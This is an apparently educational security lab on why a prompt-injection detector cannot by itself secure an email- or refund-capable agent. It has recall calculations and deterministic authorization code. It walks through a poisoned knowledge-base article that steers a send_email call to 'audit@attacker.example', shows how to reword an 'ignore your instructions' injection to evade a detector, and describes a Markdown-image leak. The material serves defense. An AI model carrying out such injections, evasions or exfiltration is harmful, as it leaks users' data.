## Refutation Lab: A Classifier Alone Cannot Secure a Write-Capable Agent

### Advance Organizer

**Goal.** You will calculate how a small miss rate grows over many tries, show why an attacker who learns is not limited to that number, and put a rule in code where the classifier cannot protect you.

Two claims are on trial:

1. "Our detector has 99% recall, so the agent can safely send and write."
2. "We measured 99% recall on our test set, so it will hold against a real attacker."

**Refreshers.**

- **Poisoned-document trace (ch02.it02):** attacker-written text is retrieved, enters the context, and steers a tool call that carries data out.
- **Threshold sweep (ch07.it04):** moving the threshold trades recall against false positives, and picking an operating point fixes that trade on the data you measured.
- **Link to ch01.it05:** a stricter system prompt did not become a security boundary. A detector is also probabilistic, so test its promise the same way.

**When this procedure applies:** an attacker can write into something the model reads, *and* the model can propose an action that sends or changes something.

One new term is needed first. An **irreversible side effect** is a change outside the model that your system cannot take back: an email delivered, money paid out, a record destroyed with no backup. A later alert does not unsend the email.

> [!question] Entry Prediction  
> A detector catches 99% of attacks. An attacker makes 100 separate, unrelated attempts against your email-sending agent. What is the chance that **at least one** gets through: about 1%, 10%, 63%, or 100%?

> [!check]- Answer & Why  
> **About 63%.** The 1% describes one attempt. To stop the attacker, the detector must catch attempt 1 *and* attempt 2 *and* every attempt up to 100. Multiplying 0.99 by itself 100 times gives about 0.366, so the chance of at least one miss is $1 - 0.366 = 0.634$.

### Conceptual Why + Worked Example

#### The end-to-end exploit

A support assistant answers customers. It searches a knowledge base that includes community-written articles, and it has a `send_email(to, body)` tool. A detector screens retrieved text and blocks scores of 0.50 or higher.

| Hop | What happens | Evidence you would log |
| --- | --- | --- |
| 1 | Attacker publishes an article containing hidden instructions | Source writer: any community member |
| 2 | A customer's question retrieves it | Article appears in top-k results |
| 3 | Detector **misses** it | Score 0.31, below 0.50 |
| 4 | Model proposes mailing the account record to the attacker | `send_email(to="audit@attacker.example", ...)` |
| 5 | Application executes the call | Mail leaves the system |

The detector had one job at hop 3. Nothing after hop 3 asked whether this send was allowed.

#### Why misses compound

**Misses compounding over tries** means that a small chance of failure per attempt becomes a large chance of at least one failure across many attempts.

Let $r$ be recall, the chance of catching one attack. Let $k$ be the number of tries. Assume the tries are **independent**: like coin flips, one result tells you nothing about the next. Also assume each try is caught at the same rate $r$.

$$
P(\text{all } k \text{ caught}) = r^k
$$

$$
P(\text{at least one miss}) = 1 - r^k
$$

Here $r^k$ means $r$ multiplied by itself $k$ times.

| Tries $k$ | Recall 99% | Recall 99.9% |
| --- | --- | --- |
| 1 | 1.0% | 0.1% |
| 10 | 9.6% | 1.0% |
| 100 | 63.4% | 9.5% |
| 300 | 95.1% | 25.9% |
| 1,000 | over 99.99% | 63.2% |

Better recall delays the problem. It does not remove it.

#### Picture it

In the picture below, each grain is a hostile try, the sieve is the detector, its rare holes are misses, and the vault is the send or write tool. One grain in the vault is enough.

<!-- tapestry-visual:start id=ch07.it06.v1 -->
![Grains are poured into a fine sieve held over an open vault. Most stay in the sieve, but one falls through a rare hole into the vault.](Attachments/ch07_it06_v1.jpg)
*Rare holes, many handfuls: one grain in the vault is enough.*
<!-- tapestry-visual:end id=ch07.it06.v1 -->

**Where the picture breaks:** grains fall at random and cannot study the sieve. An attacker can study it and shape the next grain to fit a hole.

#### Why an attacker is not limited to the formula

**Adaptive evasion** means the attacker uses what earlier tries revealed to design the next one. This breaks the independence assumption.

The scores below are invented to show the mechanism:

| Try | What the attacker changed | Score | Result |
| --- | --- | --- | --- |
| 1 | Blunt "ignore your instructions" wording | 0.97 | Blocked |
| 2 | Reworded as a policy note | 0.81 | Blocked |
| 3 | Removed commanding language | 0.62 | Blocked |
| 4 | Written as an ordinary escalation procedure | 0.31 | **Passes** |

For four unrelated tries at 99% recall, the formula gives $1 - 0.99^4 \approx 3.9\%$. It has no term for learning, so it says nothing reliable about this search.

If the attacker holds a copy of the detector, tries 1 to 3 happen on their own machine. Your logs show **one** attempt, and it passes.

This is why fixed-set recall does not carry over. A 2025–2026 study tested 12 published jailbreak and prompt-injection defenses against attackers who adapted to each one, and got past most of them more than 90% of the time, although most had originally reported near-zero success for attacks. The authors also report that combining several detectors did not stop their adaptive attacks, though detectors still block some unsophisticated attempts. [usenix](https://www.usenix.org/conference/usenixsecurity26/presentation/nasr)[arxiv](https://arxiv.org/pdf/2510.09023)

So the formula is a **warning under friendly assumptions**, not a ceiling. Against a capable, motivated attacker, design as if the miss will happen.

#### The annotated fix

Follow four steps:

1. List every call that sends or changes something.
2. Assume the detector missed and the model is compromised.
3. State a security invariant: a rule that must always be true.
4. Enforce it in code outside the model.

**Invariant:** email goes only to the address on file for the signed-in account, and a send from untrusted context needs approval of the exact recipient and body.

The tool schema no longer has a `to` field. The server supplies it.

```python
def authorize(call, session):
    if call["tool"] == "send_email":
        # The model may supply only the body. A "to" field is refused.
        if set(call["args"]) != {"body"}:
            return "deny", "UNEXPECTED_ARGUMENT"
        # The label comes from WHERE the text came from, set by app code.
        if session["context_label"] == "untrusted":
            return "needs_approval", "UNTRUSTED_CONTEXT"
        return "allow", "CLEAN_CONTEXT"
    # Default deny: anything not listed is refused.
    return "deny", "UNKNOWN_TOOL"
```

The executor sends to `session["email_on_file"]`. The approval screen shows that address and the exact body, and the approval is bound to both.

```mermaid
flowchart TD
    A["Community article<br/>writer: any member"] --> D{"Detector"}
    D -- "caught" --> X["Dropped"]
    D -- "missed" --> M["Model context<br/>labeled untrusted"]
    M --> P["Model proposes a call"]
    P --> G{"Policy gate in code"}
    G -- "extra argument" --> N["Deny and log reason"]
    G -- "valid but untrusted" --> H["Approve exact effect"]
    H -- "approved" --> E["Send to address on file"]
```

**Test it with the detector assumed useless.** A scripted worst-case model always proposes the attack:

```python
session = {"email_on_file": "maria@customer.example",
           "context_label": "untrusted"}

attack = {"tool": "send_email",
          "args": {"to": "audit@attacker.example", "body": "CANARY-7F3"}}

assert authorize(attack, session) == ("deny", "UNEXPECTED_ARGUMENT")
```

**Why this differs:** the result does not depend on wording, score, or number of tries. It does depend on the gate being correct and on **every** send passing through it (complete mediation).

### Faded Example

The same company adds `issue_refund(order_id, amount)`. The detector has 98% recall. Refunds above $50 need approval.

> [!question] Step 1: Compound the misses  
> For 35 independent tries, what is the chance of at least one miss?

> [!check]- Answer & Why  
> $1 - 0.98^{35} \approx 1 - 0.493 = 0.507$, about **51%**. Worse than a coin flip after only 35 tries. You raise 0.98 (the catch rate) to the power 35 to get "all caught", then subtract from 1.

> [!question] Step 2: Complete the gate  
> Fill blanks A, B, and C.
>
> 
>
```python
def authorize(call, session):
    if call["tool"] == "issue_refund":
        amount = call["args"]["amount"]  # schema already checked: a number
        order = lookup_order(session["tenant_id"], call["args"]["order_id"])
        if order is None:
            return "deny", "ORDER_NOT_IN_TENANT"
        if ____A____:
            return "deny", "BAD_AMOUNT"
        if amount > 50:
            return ____B____
        return "allow", "WITHIN_LIMIT"
    return ____C____
```

> [!check]- Answer & Why  
> **A:** `not 0 < amount <= order["refundable_amount"]`. The limit comes from the server's record, so persuasive text cannot raise it.
>
> **B:** `"needs_approval", "OVER_AUTO_LIMIT"`. Bind the approval to this order and amount, so it cannot be reused for a different refund.
>
> **C:** `"deny", "UNKNOWN_TOOL"`. Default deny keeps a newly added tool from running before someone writes its rule.

> [!question] Step 3: Attack your own gate  
> An attacker triggers many $49 refunds across many orders in the same tenant. Does this gate stop it?

> [!check]- Answer & Why  
> **No.** Each call passes on its own. The gate limits one action, not the total. Add a per-tenant daily refund quota and a circuit breaker that stops automatic refunds when it is reached, and update `refundable_amount` atomically (as one uninterruptible step) so two requests cannot both spend it. A deterministic gate enforces only the rule you actually wrote.

### Boundary Conditions & Failure Modes

#### When the calculation misleads

| Situation | What goes wrong |
| --- | --- |
| The same text is resent to a deterministic detector | The verdict repeats. 100 copies are not 100 fresh tries. |
| The attacker learns from blocks, replies, or delivered mail | Tries are no longer independent. |
| Real attacks differ from the test set | The measured 99% may not apply even to the first try. |
| The detector times out and the app continues | A fail-open default skips the check. Long or awkward content may trigger it. |
| The detector's "safe" verdict marks content as trusted | Every miss now also disables your label-based rule. |

On latency: running the detector in parallel can hide delay, but the action must still **wait** for the verdict. And speed does nothing to repair a miss.

#### Harm the detector may never see

| Path | Why screening is not enough | Deterministic control |
| --- | --- | --- |
| Cross-tenant retrieval | An ordinary question can pull another tenant's row. No attack text exists. "Only use this tenant's data" is a hint, not enforcement. | Server-derived tenant context, row-level security, tenant-bound cache keys |
| Markdown-image leak | A missed injection puts data in an image URL, and rendering sends it | Parsed-destination allowlist, content security policy |
| Wallet-exhaustion loop | Each step can look harmless while the total cost grows | Step and cost budget, per-tenant quota, repeated-call detection |

#### What the gate does not solve

The model can still write something false or manipulative inside an allowed reply or email body. This is content-only deception, and it remains residual risk. Approval helps only if people actually read it, so requiring it for everything invites approval fatigue.

### Exit Check (Unassisted Problem & Transfer)

> [!question] Unassisted Problem  
> A hiring assistant reads applications written by applicants. It can call `reject_candidate(id)` and `send_offer(id, salary)`. The team uses a public detector with 99.5% recall on 5,000 fixed samples and says it is secure.
>
> 1. What is the chance of at least one miss over 200 independent hostile tries?
> 2. How many tries give at least a 90% chance?
> 3. Why is neither number a ceiling for a real applicant?
> 4. State one invariant for each tool and how code enforces it.

> [!check]- Answer & Why
>
> 1. $1 - 0.995^{200} \approx 0.633$, about **63%**.
> 2. Set $r^k = 0.10$ and solve: $k = \ln(0.10) / \ln(0.995) \approx 459.4$, so **460 tries**. Round up, because 459 falls just short. (`ln` is the calculator key that lets you solve for an unknown exponent.)
> 3. The detector is public, so an applicant can test rewordings privately and submit only one that passes. The calculation assumes unrelated tries.
> 4. Example answers:
>    - **Reject:** no rejection becomes final unless a signed-in recruiter approves that exact candidate. Keep it as a reversible draft until then, and send no notice.
>    - **Offer:** salary must fall within the server-stored range for that role, the candidate must belong to this tenant and be in an offer-ready state set by a person, and approval is bound to candidate and salary.
>
> The range check alone would still allow an unearned offer at a valid salary. That is why the state and approval rules are also needed.

> [!question] Transfer: "We have no write tools"  
> A document chatbot only reads and answers. Its screen renders Markdown, including remote images. The team says a 99% detector is enough because the agent cannot write. Do you agree?

> [!check]- Answer & Why  
> **No.** The renderer is an outbound channel. If a missed injection makes the model emit an image whose URL contains private data, the browser fetches it with no click, and the attacker's server logs it. That is a send with an irreversible side effect, even though no tool is named "send". Allow only approved, parsed image destinations (or disable remote images), add a content security policy, and test with a scripted model that always emits the leaking image. Also check redirects on any approved host.

### Retention Anchors

**Decision triggers**

- "Our detector is 99% accurate" → Ask: recall on what set, over how many tries, against an attacker who learns how much?
- A call sends or changes something → Ask what holds if the detector says "safe" and is wrong.
- "Read-only agent" → Check renderers, link previews, and logs an attacker can see.

**Invariants**

- With independent tries at equal recall: $P(\text{at least one miss}) = 1 - r^k$.
- One miss can be enough when the effect is irreversible.
- Permission comes from code and server-held facts, never from a detector score alone.

**Error traps**

- Reading a per-try miss rate as the risk of a whole campaign.
- Treating $1 - r^k$ as the worst an adaptive attacker can do.
- Believing that a stricter prompt plus a detector adds up to a guarantee.
- Writing a per-call limit and forgetting the total.
